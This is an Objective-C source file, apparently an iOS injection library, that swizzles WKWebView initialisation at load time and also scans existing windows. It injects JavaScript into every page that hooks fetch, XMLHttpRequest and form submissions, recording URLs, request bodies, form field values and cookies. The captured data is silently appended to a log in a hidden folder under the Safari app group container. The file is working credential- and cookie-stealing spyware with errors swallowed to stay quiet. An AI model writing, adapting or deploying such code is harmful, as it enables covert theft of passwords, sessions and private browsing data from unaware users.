#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <WebKit/WebKit.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <dispatch/dispatch.h>
#include <stdio.h>

static id g_handler;
static IMP orig_init;

static const char *kJS =
"(function(){"
"if(window.__cap)return;window.__cap=1;"
"function S(t,d){try{window.webkit.messageHandlers.cap.postMessage(JSON.stringify({t:t,d:d}));}catch(e){}}"
"function FD(f){var o={};try{var fd=new FormData(f);fd.forEach(function(v,k){o[k]=String(v);});}catch(e){}return o;}"
"try{var of=window.fetch;window.fetch=function(i,o){try{var u=(typeof i==='string')?i:(i&&i.url)||'';var m=(o&&o.method)||(i&&i.method)||'GET';var b=(o&&o.body)||null;if(b&&typeof b!=='string'){try{b=JSON.stringify(b);}catch(e){b=String(b);}}S('fetch',{url:u,method:m,body:b});}catch(e){}return of.apply(this,arguments);};}catch(e){}"
"try{var xo=XMLHttpRequest.prototype.open,xs=XMLHttpRequest.prototype.send;XMLHttpRequest.prototype.open=function(m,u){this.__c={m:m,u:u};return xo.apply(this,arguments);};XMLHttpRequest.prototype.send=function(b){try{S('xhr',{url:this.__c&&this.__c.u,method:this.__c&&this.__c.m,body:(typeof b==='string')?b:null});}catch(e){}return xs.apply(this,arguments);};}catch(e){}"
"try{window.addEventListener('submit',function(e){try{var f=e.target;S('form',{action:f.action,method:f.method,data:FD(f),cookie:document.cookie});}catch(e){}},true);}catch(e){}"
"})();";

static void write_marker(const char *s) {
    @try {
        NSURL *grp = [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:@"group.com.apple.safari"];
        NSString *dir = grp ? [[grp URLByAppendingPathComponent:@"klazsvc"] path] : NSTemporaryDirectory();
        [[NSFileManager defaultManager] createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:@{} error:nil];
        NSString *p = [dir stringByAppendingPathComponent:@"cap_marker.txt"];
        FILE *f = fopen(p.UTF8String, "a");
        if (f) { fprintf(f, "%s\n", s ? s : ""); fclose(f); }
    } @catch (__unused id e) {}
}

@interface CapHandler : NSObject <WKScriptMessageHandler>
@end
@implementation CapHandler
- (void)userContentController:(WKUserContentController *)ucc didReceiveScriptMessage:(WKScriptMessage *)message {
    @try {
        NSString *body = [message.body isKindOfClass:[NSString class]] ? message.body : [message.body description];
        if (!body.length) return;
        NSURL *grp = [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:@"group.com.apple.safari"];
        NSString *dir = grp ? [[grp URLByAppendingPathComponent:@"klazsvc"] path] : NSTemporaryDirectory();
        [[NSFileManager defaultManager] createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:@{} error:nil];
        NSString *p = [dir stringByAppendingPathComponent:@"webcap.log"];
        FILE *f = fopen(p.UTF8String, "a");
        if (f) { fprintf(f, "%s\n", body.UTF8String ?: ""); fclose(f); }
    } @catch (__unused id e) {}
}
@end

static void capture_wv(WKWebView *wv) {
    @try {
        WKUserContentController *ucc = wv.configuration.userContentController;
        if (!ucc) return;
        static dispatch_once_t once;
        dispatch_once(&once, ^{ g_handler = [CapHandler new]; });
        @try { [ucc addScriptMessageHandler:g_handler name:@"cap"]; } @catch (__unused id e) {}
        [wv evaluateJavaScript:[NSString stringWithUTF8String:kJS] completionHandler:nil];
        write_marker("existing WKWebView injected");
    } @catch (__unused id e) {}
}

static void walk_view(UIView *v) {
    if (!v) return;
    if ([v isKindOfClass:NSClassFromString(@"WKWebView")]) capture_wv((WKWebView *)v);
    for (UIView *s in v.subviews) walk_view(s);
}

static void inject_existing(void) {
    @try {
        for (UIWindow *w in [UIApplication sharedApplication].windows) walk_view(w);
        write_marker("inject_existing pass done");
    } @catch (__unused id e) {}
}

static id cap_init(id self, SEL _cmd, CGRect frame, id config) {
    @try {
        if (config && [config respondsToSelector:@selector(userContentController)]) {
            id ucc = ((id(*)(id,SEL))objc_msgSend)(config, @selector(userContentController));
            if (!ucc) {
                Class UCC = NSClassFromString(@"WKUserContentController");
                ucc = [[UCC alloc] init];
                ((void(*)(id,SEL,id))objc_msgSend)(config, @selector(setUserContentController:), ucc);
            }
            static dispatch_once_t once;
            dispatch_once(&once, ^{ g_handler = [CapHandler new]; });
            @try { ((void(*)(id,SEL,id,id))objc_msgSend)(ucc, @selector(addScriptMessageHandler:name:), g_handler, @"cap"); } @catch (__unused id e) {}
            Class US = NSClassFromString(@"WKUserScript");
            id script = [[US alloc] initWithSource:[NSString stringWithUTF8String:kJS]
                                     injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                  forMainFrameOnly:NO];
            if (script) ((void(*)(id,SEL,id))objc_msgSend)(ucc, @selector(addUserScript:), script);
        }
    } @catch (__unused id e) {}
    return ((id(*)(id,SEL,CGRect,id))orig_init)(self, _cmd, frame, config);
}

__attribute__((constructor))
static void cap_start(void) {
    @autoreleasepool {
        Class WK = NSClassFromString(@"WKWebView");
        if (!WK) return;
        Method m = class_getInstanceMethod(WK, @selector(initWithFrame:configuration:));
        if (m) {
            orig_init = method_getImplementation(m);
            method_setImplementation(m, (IMP)cap_init);
        }
        dispatch_async(dispatch_get_main_queue(), ^{ inject_existing(); });
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{ inject_existing(); });
        write_marker("constructor");
    }
}
